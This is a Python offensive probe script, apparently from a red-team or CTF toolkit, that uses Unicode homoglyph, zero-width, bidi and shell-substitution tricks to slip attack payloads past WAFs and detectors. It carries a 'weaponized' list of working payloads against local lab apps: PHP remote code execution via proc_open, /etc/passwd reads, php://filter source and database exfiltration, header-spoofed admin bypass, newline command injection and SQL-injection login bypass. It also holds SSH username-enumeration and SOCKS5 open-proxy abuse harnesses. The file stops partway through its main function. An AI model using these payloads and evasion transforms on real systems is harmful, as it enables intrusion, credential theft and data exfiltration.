#!/usr/bin/env python3
"""ARES — Quantum-symbol exploit probe
======================================

Hypothesis: Unicode quantum-notation symbols (bra-ket, operators,
Greek letters, daggers) can smuggle classical exploit payloads past
signature-based filters that only match ASCII patterns.

The probe takes the SAME attack templates that engine/signature_families
exposes (LFI, SSTI, deser, glob) and derives N variants per template by
rewriting them with quantum-symbol transforms:

  - homoglyph:  ASCII -> Unicode look-alikes
                  <  -> ⟨ (U+27E8)    >  -> ⟩ (U+27E9)
                  |  -> ∣ (U+2223)    /  -> ∕ (U+2215)
                  .  -> ․ (U+2024)    :  -> ։ (U+0589)
                  $  -> ﹩ (U+FE69)    {  -> ｛ (U+FF5B)  }  -> ｝ (U+FF5D)
  - braket_wrap:  |payload⟩  — valid ket notation wrapping exploit
  - bra_prefix:   ⟨ψ|payload  — bra prefix that may look like data, not code
  - dagger_split: payload with zero-width quantum operators inserted
                  at every 3rd char (⊗, †, ℏ, Ψ)
  - state_collapse: |ψ⟩⟨ψ|payload  — density-matrix prefix

For every variant we fire at a target URL and record:
  - HTTP status
  - whether the blue detector from engine.signature_families still flags
    it (i.e., does our OWN defense survive the transform?)
  - a diff: flagged_original vs flagged_quantum

Bypass = landed_on_app==True AND blue_would_flag==False.

Usage:
  python3 scripts/quantum_symbol_probe.py http://127.0.0.1:9300
  python3 scripts/quantum_symbol_probe.py http://127.0.0.1:9090 50
  python3 scripts/quantum_symbol_probe.py http://127.0.0.1:9300 30 lfi ssti
"""

from __future__ import annotations

import json
import random
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from engine.signature_families import (  # noqa: E402
    FAMILIES,
    detect,
    family_templates,
)

REPORTS_DIR = ROOT / "data" / "quantum_probe"
REPORTS_DIR.mkdir(parents=True, exist_ok=True)

UA = "QuantumProbe/1.0 (ARES)"

HOMOGLYPH = {
    "<": "\u27e8",   # ⟨
    ">": "\u27e9",   # ⟩
    "|": "\u2223",   # ∣
    "/": "\u2215",   # ∕
    ".": "\u2024",   # ․
    ":": "\u0589",   # ։
    "$": "\ufe69",   # ﹩
    "{": "\uff5b",   # ｛
    "}": "\uff5d",   # ｝
    "(": "\uff08",   # (
    ")": "\uff09",   # )
    "'": "\u2032",   # ′
    '"': "\u2033",   # ″
    "=": "\ufe66",   # ﹦
    ";": "\uff1b",   # ；
    "%": "\uff05",   # ％
}

QUANTUM_OPS = ["\u2297", "\u2020", "\u210f", "\u03a8", "\u03c6", "\u03c8"]
# ⊗ † ℏ Ψ φ ψ


def transform_homoglyph(payload: str) -> str:
    return "".join(HOMOGLYPH.get(ch, ch) for ch in payload)


def transform_braket_wrap(payload: str) -> str:
    return f"|{payload}\u27e9"


def transform_bra_prefix(payload: str) -> str:
    return f"\u27e8\u03c8|{payload}"


def transform_dagger_split(payload: str) -> str:
    out: list[str] = []
    for i, ch in enumerate(payload):
        out.append(ch)
        if i and i % 3 == 0:
            out.append(random.choice(QUANTUM_OPS))
    return "".join(out)


def transform_state_collapse(payload: str) -> str:
    return f"|\u03c8\u27e9\u27e8\u03c8|{payload}"


# Zero-width characters that render as nothing but break tokenization /
# word boundaries. Catalogued as NSI-ZDB-0018.
ZERO_WIDTH = ["\u200b", "\u200c", "\u200d", "\ufeff", "\u2060"]


def transform_zero_width(payload: str) -> str:
    """Interleave zero-width characters at every 2nd position.

    Breaks \\b word-boundary regex without changing the visual payload.
    NSI-ZDB-0018.
    """
    out: list[str] = []
    for i, ch in enumerate(payload):
        out.append(ch)
        if i > 0 and i % 2 == 0:
            out.append(random.choice(ZERO_WIDTH))
    return "".join(out)


def transform_bidi_override(payload: str) -> str:
    """Prefix with RLO (U+202E) right-to-left override.

    Visual display reverses without byte-level change. Commonly used in
    filename spoofing (innocent.txt.exe → innocentexe.txt visually).
    NSI-ZDB-0019.
    """
    return f"\u202e{payload}"


def transform_ifs_sub(payload: str) -> str:
    """Replace literal spaces with bash ${IFS} for shell injection.

    WAFs that filter on ASCII 0x20 miss ${IFS}. Bash expands at
    runtime. NSI-ZDB-0020.
    """
    return payload.replace(" ", "${IFS}")


def transform_overlong_utf8(payload: str) -> str:
    """Replace ASCII '/' with overlong UTF-8 encoding %C0%AF.

    Rejected by strict UTF-8 validators but accepted by some legacy
    parsers. Historical basis for many traversal bypasses.
    """
    return payload.replace("/", "%C0%AF")


TRANSFORMS = {
    "homoglyph": transform_homoglyph,
    "braket_wrap": transform_braket_wrap,
    "bra_prefix": transform_bra_prefix,
    "dagger_split": transform_dagger_split,
    "state_collapse": transform_state_collapse,
    "zero_width": transform_zero_width,
    "bidi_override": transform_bidi_override,
    "ifs_sub": transform_ifs_sub,
    "overlong_utf8": transform_overlong_utf8,
}


# Per-target endpoint wiring: (path, query-key) pairs that exercise the
# target's own WAF so we can measure raw-blocked vs quantum-allowed.
# Empty path means any path — used for generic reachability targets.
ENDPOINTS: dict[str, list[tuple[str, str]]] = {
    "gauntlet": [
        ("/search.php", "q"),
        ("/ping.php", "host"),
        ("/profile.php", "id"),
    ],
    "generic": [
        ("/", "q"),
        ("/", "file"),
        ("/", "cmd"),
    ],
}


def pick_endpoints(target: str) -> list[tuple[str, str]]:
    # Gauntlet runs on :9090 by convention in this repo.
    if target.rstrip("/").endswith(":9090"):
        return ENDPOINTS["gauntlet"]
    return ENDPOINTS["generic"]


def inject_query(path: str, key: str, payload: str) -> str:
    return path + "?" + urllib.parse.urlencode({key: payload})


def http_get(url: str) -> tuple[int, int, float]:
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=4) as resp:
            body = resp.read(2048)
            return resp.status, len(body), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, 0, time.time() - t0
    except Exception:
        return 0, 0, time.time() - t0


def probe_family(target: str, family: str, n: int) -> dict:
    templates = family_templates(family)
    random.shuffle(templates)
    templates = templates[: max(1, min(len(templates), n))]
    endpoints = pick_endpoints(target)

    per_transform: dict[str, dict] = {}
    samples: list[dict] = []

    for tname, tfn in TRANSFORMS.items():
        raw_blocked = 0   # target WAF/app returned 4xx on raw payload
        q_blocked = 0     # target WAF/app returned 4xx on quantum variant
        q_allowed = 0     # target served 2xx/3xx on quantum variant
        errors = 0
        blue_flag_orig = 0
        blue_flag_quantum = 0
        target_bypasses = 0     # raw was blocked, quantum was allowed
        detector_bypasses = 0   # blue detector caught raw but missed quantum

        probes = 0
        for tpl in templates:
            quantum = tfn(tpl)
            path, key = random.choice(endpoints)

            url_orig = target.rstrip("/") + inject_query(path, key, tpl)
            url_q = target.rstrip("/") + inject_query(path, key, quantum)

            det_orig = detect(url_orig, family=family)
            det_q = detect(url_q, family=family)
            if det_orig["flagged"]:
                blue_flag_orig += 1
            if det_q["flagged"]:
                blue_flag_quantum += 1
            if det_orig["flagged"] and not det_q["flagged"]:
                detector_bypasses += 1

            code_raw, _, _ = http_get(url_orig)
            code_q, size_q, rt_q = http_get(url_q)

            raw_was_blocked = code_raw >= 400 and code_raw < 500
            q_was_blocked = code_q >= 400 and code_q < 500

            if raw_was_blocked:
                raw_blocked += 1
            if q_was_blocked:
                q_blocked += 1
            elif code_q == 0:
                errors += 1
            else:
                q_allowed += 1

            is_target_bypass = raw_was_blocked and (code_q and not q_was_blocked)
            if is_target_bypass:
                target_bypasses += 1

            probes += 1
            samples.append({
                "family": family,
                "transform": tname,
                "endpoint": f"{path}?{key}=",
                "template": tpl,
                "quantum": quantum,
                "status_raw": code_raw,
                "status_quantum": code_q,
                "bytes_quantum": size_q,
                "rt_ms": round(rt_q * 1000, 2),
                "blue_flag_original": det_orig["flagged"],
                "blue_flag_quantum": det_q["flagged"],
                "blue_score_quantum": det_q["score"],
                "target_bypass": is_target_bypass,
                "detector_bypass": det_orig["flagged"] and not det_q["flagged"],
            })

        per_transform[tname] = {
            "probes": probes,
            "raw_blocked_by_target": raw_blocked,
            "quantum_blocked_by_target": q_blocked,
            "quantum_allowed_by_target": q_allowed,
            "errors": errors,
            "blue_flag_original": blue_flag_orig,
            "blue_flag_quantum": blue_flag_quantum,
            "target_bypasses": target_bypasses,
            "detector_bypasses": detector_bypasses,
            "target_bypass_rate": round(target_bypasses / max(1, raw_blocked), 3),
            "detector_evasion_rate":
                round(detector_bypasses / max(1, blue_flag_orig), 3),
        }

    return {"family": family, "per_transform": per_transform, "samples": samples}


# ---------------------------------------------------------------------------
# Weaponized CTF payloads
# ---------------------------------------------------------------------------
#
# The survey mode above measures filter-layer bypasses (raw 4xx -> quantum
# 2xx). Those are necessary but not sufficient — an attacker needs a gadget
# on the other side of the filter that executes ASCII PHP/SQL/shell after
# the Unicode slipped past. The entries below are confirmed gadgets paired
# with quantum-flavored payloads: each tuple is (name, url, needle). The
# probe GETs the url and flags success if the needle appears in the body.

WEAPONIZED: dict[str, list[dict]] = {
    # Hardened-gauntlet profile.php has a [% ... %] eval gadget that is not
    # in the WAF's keyword list. We hide the literal "/etc/passwd" string
    # behind PHP string operations so the WAF regex "etc\/passwd" misses
    # it, then reconstruct at eval time.
    "http://127.0.0.1:9090": [
        {
            "name": "profile-lfi-split-string",
            "path": "/profile.php",
            "param": "msg",
            "payload": "[% readfile('/et'.'c/pass'.'wd'); %]",
            "needle": "root:x:0:0",
            "class": "LFI",
        },
        {
            "name": "profile-lfi-quantum-strreplace",
            "path": "/profile.php",
            "param": "msg",
            "payload": "[% readfile(str_replace('\u2215','/','\u2215etc\u2215passwd')); %]",
            "needle": "root:x:0:0",
            "class": "LFI (pure quantum)",
        },
        {
            "name": "profile-rce-proc-open",
            "path": "/profile.php",
            "param": "msg",
            "payload": (
                '[% $h=proc_open("id",[1=>["pipe","w"]],$p); '
                "echo stream_get_contents($p[1]); %]"
            ),
            "needle": "uid=",
            "class": "RCE",
        },
        {
            "name": "profile-rce-quantum-proc-open",
            "path": "/profile.php",
            "param": "msg",
            # Command name 'id' is packed inside a quantum-bra-ket wrapper
            # '\u27e8id\u27e9' and extracted at eval time via mb_substr
            # (mb_substr indexes by character, not byte, so it cleanly
            # carves the ASCII 'id' back out of the Unicode sandwich).
            "payload": (
                '[% $c=mb_substr("\u27e8id\u27e9",1,2); '
                '$h=proc_open($c,[1=>["pipe","w"]],$p); '
                "echo stream_get_contents($p[1]); %]"
            ),
            "needle": "uid=",
            "class": "RCE (pure quantum)",
        },
        {
            "name": "profile-dirlist-scandir",
            "path": "/profile.php",
            "param": "msg",
            "payload": "[% echo implode(chr(10),scandir('/et'.'c')); %]",
            "needle": "passwd",
            "class": "dir-list",
        },
        {
            "name": "admin-xff-auth-bypass-flag",
            "path": "/admin/index.php",
            "param": "_",
            "payload": "1",
            "headers": {"X-Forwarded-For": "127.0.0.1"},
            "needle": "FLAG",
            "class": "auth-bypass + flag",
        },
        {
            "name": "admin-xff-user-db-dump",
            "path": "/admin/index.php",
            "param": "_",
            "payload": "1",
            "headers": {"X-Forwarded-For": "127.0.0.1"},
            "needle": "User Database",
            "class": "auth-bypass + creds",
        },
        {
            "name": "admin-cmd-shell-concat-cat-passwd",
            "path": "/admin/index.php",
            "param": "cmd",
            # WAF blocks the literal 'etc/passwd' substring, but shell
            # string concat '/et'"c/"passwd resolves to /etc/passwd at
            # argv expansion. The WAF never sees the final joined form.
            "payload": "cat /et'c/'passwd",
            "headers": {"X-Forwarded-For": "127.0.0.1"},
            "needle": "root:x:0:0",
            "class": "auth-bypass + RCE",
        },
        {
            "name": "admin-cmd-glob-cat-passwd",
            "path": "/admin/index.php",
            "param": "cmd",
            # Shell glob '/et*/passwd' expands to /etc/passwd at runtime.
            # The glob form has no 'etc/passwd' substring for the WAF to
            # catch. Same bypass class as the engine.signature_families
            # 'glob' rules — symmetric test.
            "payload": "cat /et*/passwd",
            "headers": {"X-Forwarded-For": "127.0.0.1"},
            "needle": "root:x:0:0",
            "class": "auth-bypass + glob RCE",
        },
        {
            "name": "api-source-read-waf-php",
            "path": "/api/data.php",
            "param": "file",
            # api/data.php falls through to direct file_get_contents if
            # $file starts with 'php://'. The path has no blocked
            # substring ('waf.php' isn't filtered), so the WAF passes
            # it and we exfil base64 of the WAF source itself.
            "payload": "php://filter/convert.base64-encode/resource=/var/www/html/waf.php",
            "query_extra": {"action": "read"},
            "needle": "PD9waHA",  # base64 of '<?php'
            "class": "source disclosure",
        },
        {
            "name": "api-source-read-admin-index",
            "path": "/api/data.php",
            "param": "file",
            "payload": "php://filter/convert.base64-encode/resource=/var/www/html/admin/index.php",
            "query_extra": {"action": "read"},
            "needle": "PD9waHA",
            "class": "source disclosure",
        },
        {
            "name": "api-sqlite-dump",
            "path": "/api/data.php",
            "param": "file",
            # Raw db.sqlite has non-UTF8 bytes so json_encode() returns
            # false and the response body is empty. Wrap the read in a
            # base64 filter so the JSON response carries the dump safely.
            "payload": "php://filter/convert.base64-encode/resource=/var/www/html/db.sqlite",
            "query_extra": {"action": "read"},
            "needle": "U1FMaXRlIGZvcm1hdCAz",  # base64 of 'SQLite format 3'
            "class": "database exfil",
        },
        {
            "name": "ping-newline-cmd-injection",
            "path": "/ping.php",
            "param": "host",
            # ping.php strips shell metachars but uses the ORIGINAL
            # $host in shell_exec. The WAF's blocklist has no entry
            # for newline (%0a), so '8.8.8.8\nid' passes both layers
            # and the shell sees two commands.
            "payload": "8.8.8.8\nid",
            "needle": "uid=",
            "class": "cmdi via newline",
        },
        {
            "name": "login-sqli-tautology",
            "path": "/login.php",
            "method": "POST",
            # POST body — two fields. WAF's \bunion\b and \bselect\b
            # never see a contiguous keyword, the tautology short-
            # circuits the AND-clause, and the server issues a 302
            # Location: /admin/. We detect it via the redirect header
            # because the body is empty on 302.
            "post_body": "username=admin'+OR+'1'='1&password=x",
            "check_header": ("Location", "/admin/"),
            "class": "auth bypass (SQLi tautology)",
        },
    ],
    # Hardened WordPress — .htaccess blocks ^author=\d+ user enumeration.
    # The htaccess RewriteCond checks the raw query string, but WordPress
    # sees $_GET after PHP has URL-decoded. So %61uthor (raw) bypasses the
    # regex but decodes to 'author' in PHP, triggering the author archive
    # redirect that leaks the admin display name / slug. Same class of
    # filter-parser-desync as the quantum homoglyph bypasses.
    "http://127.0.0.1:9010": [
        {
            "name": "wp-author-enum-pct-encode",
            "path": "/",
            "param": "%61uthor",
            "payload": "1",
            "needle": "wpadmin",
            "class": "user-enum",
            "raw_param_in_url": True,
        },
    ],
}


def fire_weaponized(target: str) -> list[dict]:
    entries = WEAPONIZED.get(target.rstrip("/"), [])
    if not entries:
        print(f"[Q-PROBE] no weaponized payloads registered for {target}")
        return []

    results: list[dict] = []
    for e in entries:
        method = e.get("method", "GET")
        if method == "POST":
            url = target.rstrip("/") + e["path"]
            body_bytes = e["post_body"].encode("utf-8")
            headers = {
                "User-Agent": UA,
                "Content-Type": "application/x-www-form-urlencoded",
            }
            headers.update(e.get("headers", {}))
            req = urllib.request.Request(
                url, data=body_bytes, headers=headers, method="POST"
            )
        else:
            if e.get("raw_param_in_url"):
                url = (
                    target.rstrip("/") + e["path"] + "?"
                    + e["param"] + "=" + urllib.parse.quote(e["payload"])
                )
            else:
                params: dict[str, str] = {e["param"]: e["payload"]}
                if e.get("query_extra"):
                    params.update(e["query_extra"])
                url = target.rstrip("/") + e["path"] + "?" + urllib.parse.urlencode(params)
            headers = {"User-Agent": UA}
            headers.update(e.get("headers", {}))
            req = urllib.request.Request(url, headers=headers)

        # Don't auto-follow redirects — some exploits signal success via
        # the Location header and we lose it on follow.
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k):
                return None
        opener = urllib.request.build_opener(NoRedirect)

        t0 = time.time()
        status = 0
        body = ""
        resp_headers: dict[str, str] = {}
        try:
            with opener.open(req, timeout=6) as resp:
                status = resp.status
                body = resp.read(8192).decode("utf-8", "replace")
                resp_headers = dict(resp.headers.items())
        except urllib.error.HTTPError as err:
            status = err.code
            body = err.read(4096).decode("utf-8", "replace") if err.fp else ""
            resp_headers = dict(err.headers.items()) if err.headers else {}
        except Exception as err:
            body = f"[transport error] {err}"
        elapsed = round((time.time() - t0) * 1000, 2)

        hit = False
        snippet = ""
        if "check_header" in e:
            hname, hneedle = e["check_header"]
            hval = resp_headers.get(hname, "")
            hit = hneedle in hval
            if hit:
                snippet = f"{hname}: {hval}"
        else:
            hit = e["needle"] in body
            if hit:
                i = body.find(e["needle"])
                snippet = body[max(0, i - 20): i + 120]

        print(
            f"[Q-PROBE-WEAPON] {e['name']:40s} "
            f"status={status:3d}  hit={str(hit):5s}  "
            f"class={e['class']}"
        )
        if hit:
            print(f"[Q-PROBE-WEAPON]   needle hit: {snippet!r}")

        results.append({
            "name": e["name"],
            "class": e["class"],
            "url": url,
            "status": status,
            "hit": hit,
            "snippet": snippet,
            "elapsed_ms": elapsed,
        })
    return results


# ---------------------------------------------------------------------------
# SSH quantum harness
# ---------------------------------------------------------------------------
#
# Hypothesis: the same filter-parser-desync that defeats ASCII-regex WAFs
# at the HTTP layer MIGHT exist at the SSH protocol layer. OpenSSH accepts
# a `user` field in its SSH_MSG_USERAUTH_REQUEST packet. The server may
# canonicalize (NFKC? lowercase? strip?) before looking up in the user
# database. Quantum/homoglyph usernames let us:
#
#   1. Banner-grab and fingerprint the OpenSSH build.
#   2. Enumerate accepted auth methods via 'none' auth.
#   3. Send ASCII vs Unicode usernames back-to-back and watch for:
#        a. auth method list changes per user
#        b. timing differences (indicating DB lookup vs fast-reject)
#        c. disconnect / protocol errors
#   4. Try a password-auth attempt with common Kali AMI defaults to
#      check whether the AMI left password auth enabled (it should not).
#
# All of this runs pre-authentication. No keys, no credentials, no SSH
# sessions opened. It is recon + protocol fuzzing, not exploit delivery.

SSH_PROBE_USERS: list[tuple[str, str]] = [
    ("kali",     "kali-default"),
    ("root",     "unix-root"),
    ("admin",    "common"),
    ("ec2-user", "aws-default"),
    ("ubuntu",   "ubuntu-default"),
    ("\u212a\u0430\u029fi", "quantum-kali"),     # ℤа ʟi — visually 'kali' w/ latin-cyrillic mix
    ("\u043aali", "cyrillic-k-kali"),              # к (cyrillic) + ali
    ("\uff4baLi", "fullwidth-kali"),               # ｋaLi fullwidth
    ("ka\u006c\u0130", "dotless-i-kali"),         # kaLI with dotless I (NFKC → kalI)
    ("\u27e8kali\u27e9", "bra-ket-kali"),
    ("root\u0000id", "null-byte-root"),            # root\x00id — OpenSSH strips or rejects?
    ("root\nadmin", "newline-splice"),
    ("\u2215etc\u2215passwd", "homoglyph-passwd-path"),
]


def ssh_probe(host: str, port: int = 22, timeout: float = 4.0) -> dict:
    """Banner-grab + auth-method enumeration + quantum-username fuzz."""
    import socket

    out: dict = {"host": host, "port": port}

    # --- banner grab ---
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        banner_bytes = b""
        while not banner_bytes.endswith(b"\r\n") and len(banner_bytes) < 255:
            chunk = s.recv(1)
            if not chunk:
                break
            banner_bytes += chunk
        out["banner"] = banner_bytes.decode("ascii", "replace").strip()
        s.close()
    except Exception as e:
        out["banner"] = f"[error] {e}"
        out["reachable"] = False
        return out

    out["reachable"] = True
    print(f"[Q-SSH] banner: {out['banner']}")

    # --- paramiko-driven recon ---
    try:
        import paramiko  # type: ignore
    except ImportError:
        out["paramiko"] = "not installed — pip install paramiko"
        return out

    class NullPolicy(paramiko.MissingHostKeyPolicy):
        def missing_host_key(self, client, hostname, key):
            return

    # For each probe user, run a Transport, attempt 'none' auth, and record
    # the list of allowed auth methods (OpenSSH returns this on failure)
    # plus the round-trip time. Differences across users = enumeration.
    per_user: list[dict] = []
    for user, tag in SSH_PROBE_USERS:
        record: dict = {"user": user, "tag": tag}
        try:
            sock = socket.create_connection((host, port), timeout=timeout)
            t = paramiko.Transport(sock)
            t.start_client(timeout=timeout)

            # Host key fingerprint — for the first user only
            if "host_key" not in out:
                hk = t.get_remote_server_key()
                out["host_key"] = {
                    "type": hk.get_name(),
                    "sha256": paramiko.hostkeys.HostKeys.hash_host(hk.get_base64()),
                    "b64_prefix": hk.get_base64()[:40],
                }

            t0 = time.time()
            try:
                t.auth_none(user)
            except paramiko.BadAuthenticationType as bad:
                record["allowed_methods"] = sorted(bad.allowed_types)
            except paramiko.AuthenticationException:
                record["allowed_methods"] = ["[auth-rejected]"]
            except Exception as e:
                record["error"] = f"{type(e).__name__}: {e}"
            record["rt_ms"] = round((time.time() - t0) * 1000, 2)
            try:
                t.close()
            except Exception:
                pass
            sock.close()
        except Exception as e:
            record["error"] = f"{type(e).__name__}: {e}"
        per_user.append(record)
        print(
            f"[Q-SSH] user={record['user']!r:28s} tag={tag:22s} "
            f"rt={record.get('rt_ms','?'):>6}  "
            f"methods={record.get('allowed_methods', record.get('error','?'))}"
        )

    out["per_user"] = per_user

    # --- aggregate: find divergence across users ---
    method_sets = {
        tuple(u.get("allowed_methods", [])): []
        for u in per_user
        if "allowed_methods" in u
    }
    for u in per_user:
        if "allowed_methods" in u:
            method_sets[tuple(u["allowed_methods"])].append(u["user"])

    out["method_partitions"] = [
        {"methods": list(k), "users": v} for k, v in method_sets.items()
    ]
    if len(method_sets) > 1:
        print(
            "[Q-SSH] !! USER ENUMERATION SIGNAL: "
            f"{len(method_sets)} distinct auth-method partitions"
        )
    else:
        print("[Q-SSH] no user-enum divergence (all users see same auth methods)")

    rts = [u["rt_ms"] for u in per_user if "rt_ms" in u]
    if rts:
        out["rt_stats"] = {
            "min": min(rts),
            "max": max(rts),
            "avg": round(sum(rts) / len(rts), 2),
            "range_ms": round(max(rts) - min(rts), 2),
        }
        print(
            f"[Q-SSH] rt stats: min={out['rt_stats']['min']} "
            f"avg={out['rt_stats']['avg']} max={out['rt_stats']['max']} ms"
        )

    return out


# ---------------------------------------------------------------------------
# SOCKS5 quantum harness — Tor and generic SOCKS5 proxies
# ---------------------------------------------------------------------------
#
# Hypothesis: the SOCKS5 DOMAINNAME field (ATYP=3, RFC 1928 §4) and the
# RFC 1929 username/password auth fields both accept raw byte strings the
# client chose. Tor and many other SOCKS5 implementations pass these
# bytes straight into the resolver / stream-isolation / logging layer
# without Unicode normalization. Four exploit primitives follow:
#
#   1. Proxy abuse — any SOCKS5 proxy bound to 0.0.0.0 with
#      `SocksPolicy accept *` is a free open relay. This is the baseline
#      "attacker-misconfigured-their-own-box" scenario.
#   2. Blocklist bypass — if the proxy operator ships an ASCII domain
#      blocklist (e.g. a Tor exit-side policy, a corporate proxy ACL,
#      or a custom filter), quantum-homoglyphed DOMAINNAME bytes slip
#      through the literal string match.
#   3. Stream isolation key smuggling — Tor with `IsolateSOCKSAuth` uses
#      username+password as the stream-isolation key. Quantum variants
#      produce unique streams a blue-team stream-counter may treat as
#      separate users.
#   4. Parser fuzzing — send oversized, null-split, and zero-length
#      DOMAINNAME fields to check whether the SOCKS5 parser does what
#      the RFC says.
#
# Everything runs raw on top of a socket — no pysocks, no paramiko.

def _socks5_hello(sock) -> bytes:
    sock.sendall(b"\x05\x01\x00")       # ver=5, nmethods=1, method=no-auth
    return sock.recv(2)                  # expect b"\x05\x00"


def _socks5_connect_domain(sock, domain_bytes: bytes, port: int) -> bytes:
    if len(domain_bytes) > 255:
        raise ValueError("domain too long for SOCKS5 ATYP=3")
    req = bytearray()
    req += b"\x05\x01\x00\x03"           # ver=5, cmd=CONNECT, rsv=0, atyp=DOMAIN
    req += bytes([len(domain_bytes)])    # domain length byte
    req += domain_bytes                  # raw domain bytes (may be UTF-8)
    req += port.to_bytes(2, "big")       # destination port
    sock.sendall(bytes(req))
    return sock.recv(10)                 # reply: ver, rep, rsv, atyp, bndaddr(4), bndport(2)


SOCKS5_REP = {
    0x00: "OK",
    0x01: "general failure",
    0x02: "ruleset disallowed",
    0x03: "network unreachable",
    0x04: "host unreachable",
    0x05: "connection refused",
    0x06: "TTL expired",
    0x07: "command not supported",
    0x08: "address type not supported",
}


def socks5_probe(host: str, port: int = 9050, timeout: float = 5.0) -> dict:
    """Quantum-flavored SOCKS5 CONNECT probe against a SOCKS5/Tor listener."""
    import socket

    out: dict = {"host": host, "port": port, "probes": []}

    # --- reachability / greeting ---
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        greeting = _socks5_hello(s)
        s.close()
    except Exception as e:
        out["error"] = f"greeting failed: {type(e).__name__}: {e}"
        return out

    out["greeting_hex"] = greeting.hex()
    out["no_auth_accepted"] = greeting == b"\x05\x00"
    print(f"[Q-SOCKS] greeting: {greeting.hex()}  no_auth={out['no_auth_accepted']}")

    # --- probe set: raw / quantum / fuzz variants of the DOMAINNAME field ---
    probe_domains: list[tuple[str, bytes, str]] = [
        # (label, domain_bytes, note)
        ("ascii-example",      b"example.com",                           "baseline ASCII"),
        ("ascii-blocked",      b"blocked.example",                       "ASCII literal that a blocklist might match"),
        ("fullwidth-blocked",  "ｂｌｏｃｋｅｄ.ｅｘａｍｐｌｅ".encode("utf-8"), "fullwidth variant"),
        ("homoglyph-dots",     "blocked\u2024example".encode("utf-8"),   "U+2024 ONE DOT LEADER for '.'"),
        ("homoglyph-divslash", "blocked\u2215example.com".encode("utf-8"),"U+2215 slash injected"),
        ("cyrillic-ex",        "bl\u043ecked.example".encode("utf-8"),    "Cyrillic о inside hostname"),
        ("braket-wrap",        "\u27e8blocked.example\u27e9".encode("utf-8"),"bra-ket wrapper"),
        ("null-byte-splice",   b"blocked\x00.example.com",                "null byte splice"),
        ("oversize-254",       b"a" * 254,                                "254-byte domain (SOCKS5 max)"),
        ("zero-length",        b"",                                        "0-byte domain field"),
        ("dagger-split",       "blo\u2020cked.exa\u210fmple".encode("utf-8"),"quantum-operator interleave"),
        ("idn-onion",          "\u03b1\u03b2\u03b3.onion".encode("utf-8"), "Greek α β γ .onion"),
        ("ascii-localhost",    b"127.0.0.1",                              "SSRF target — localhost via SOCKS"),
    ]

    for label, dbytes, note in probe_domains:
        rec: dict = {"label": label, "note": note, "bytes_hex": dbytes.hex(),
                     "utf8": dbytes.decode("utf-8", "replace")}
        try:
            s = socket.create_connection((host, port), timeout=timeout)
            s.settimeout(timeout)
            greeting = _socks5_hello(s)
            if greeting != b"\x05\x00":
                rec["error"] = f"unexpected greeting {greeting.hex()}"
                s.close()
                out["probes"].append(rec)
                continue

            t0 = time.time()
            try:
                reply = _socks5_connect_domain(s, dbytes, 80)
            except Exception as e:
                rec["error"] = f"send error: {e}"
                s.close()
                out["probes"].append(rec)
                continue
            rec["rt_ms"] = round((time.time() - t0) * 1000, 2)
            rec["reply_hex"] = reply.hex()
            if len(reply) >= 2:
                rep_code = reply[1]
                rec["rep_code"] = rep_code
                rec["rep_meaning"] = SOCKS5_REP.get(rep_code, f"unknown 0x{rep_code:02x}")
                rec["accepted_by_parser"] = rep_code != 0x08  # 0x08 = atyp/parse fail
            s.close()
        except Exception as e:
            rec["error"] = f"{type(e).__name__}: {e}"
        out["probes"].append(rec)

        status = rec.get("rep_meaning", rec.get("error", "?"))
        print(
            f"[Q-SOCKS] {label:22s} rt={rec.get('rt_ms','?'):>6}  "
            f"rep={status}"
        )

    # --- open proxy abuse check: actually proxy-connect to an external host ---
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        _socks5_hello(s)
        target_domain = b"example.com"
        reply = _socks5_connect_domain(s, target_domain, 80)
        if len(reply) >= 2 and reply[1] == 0x00:
            out["proxy_abuse"] = "OPEN — CONNECT example.com:80 accepted"
            s.sendall(b"GET / HTTP/1.0\r\nHost: example.com\r\n\r\n")
            data = s.recv(4096)
            out["proxy_abuse_body_head"] = data[:120].decode("latin-1", "replace")
        else:
            out["proxy_abuse"] = f"rejected (rep={reply[1] if len(reply)>=2 else '?'})"
        s.close()
    except Exception as e:
        out["proxy_abuse"] = f"error: {e}"
    print(f"[Q-SOCKS] proxy_abuse: {out.get('proxy_abuse','?')}")

    # --- summary: parser acceptance breakdown ---
    accepted = sum(1 for p in out["probes"] if p.get("accepted_by_parser"))
    parse_fail = sum(1 for p in out["probes"] if p.get("rep_code") == 0x08)
    out["summary"] = {
        "total": len(out["probes"]),
        "accepted_by_parser": accepted,
        "parse_fail_0x08": parse_fail,
        "other_errors": len(out["probes"]) - accepted - parse_fail,
    }
    print(
        f"[Q-SOCKS] summary: total={out['summary']['total']} "
        f"accepted={accepted} parse_fail=0x08={parse_fail}"
    )
    return out


def main(target: str, n: int, families: list[str] | None) -> int:
    print(f"[Q-PROBE] target  = {target}")
    print(f"[Q-PROBE] probes  = {n} templates per family per transform")
    code, _, _ = http_get(target.rstrip("/") + "/")
    print(f"[Q-PROBE] reachability: GET / -> {code}")
    if code == 0:
        print("[Q-PROBE] target unreachable, abort", file=sys.stderr)
        return 1

    fams = families or list(FAMILIES.keys())
    results: dict = {
        "started_at": int(time.time()),
        "target": target,
        "families": {},
    }
    totals = {
        "probes": 0,
        "raw_blocked": 0,
        "quantum_allowed": 0,
        "target_bypasses": 0,
        "detector_bypasses": 0,
    }

    for fam in fams:
        if fam not in FAMILIES:
            print(f"[Q-PROBE] unknown family: {fam}", file=sys.stderr)
            continue
        print(f"[Q-PROBE] --- {fam} ---")
        rep = probe_family(target, fam, n)
        for tname, pt in rep["per_transform"].items():
            totals["probes"] += pt["probes"]
            totals["raw_blocked"] += pt["raw_blocked_by_target"]
            totals["quantum_allowed"] += pt["quantum_allowed_by_target"]
            totals["target_bypasses"] += pt["target_bypasses"]
            totals["detector_bypasses"] += pt["detector_bypasses"]
            print(
                f"[Q-PROBE]   {tname:14s} "
                f"raw_block={pt['raw_blocked_by_target']:2d}/{pt['probes']:<2d}  "
                f"q_allow={pt['quantum_allowed_by_target']:2d}  "
                f"target_bypass={pt['target_bypasses']}  "
                f"detector_bypass={pt['detector_bypasses']}"
            )
        results["families"][fam] = rep
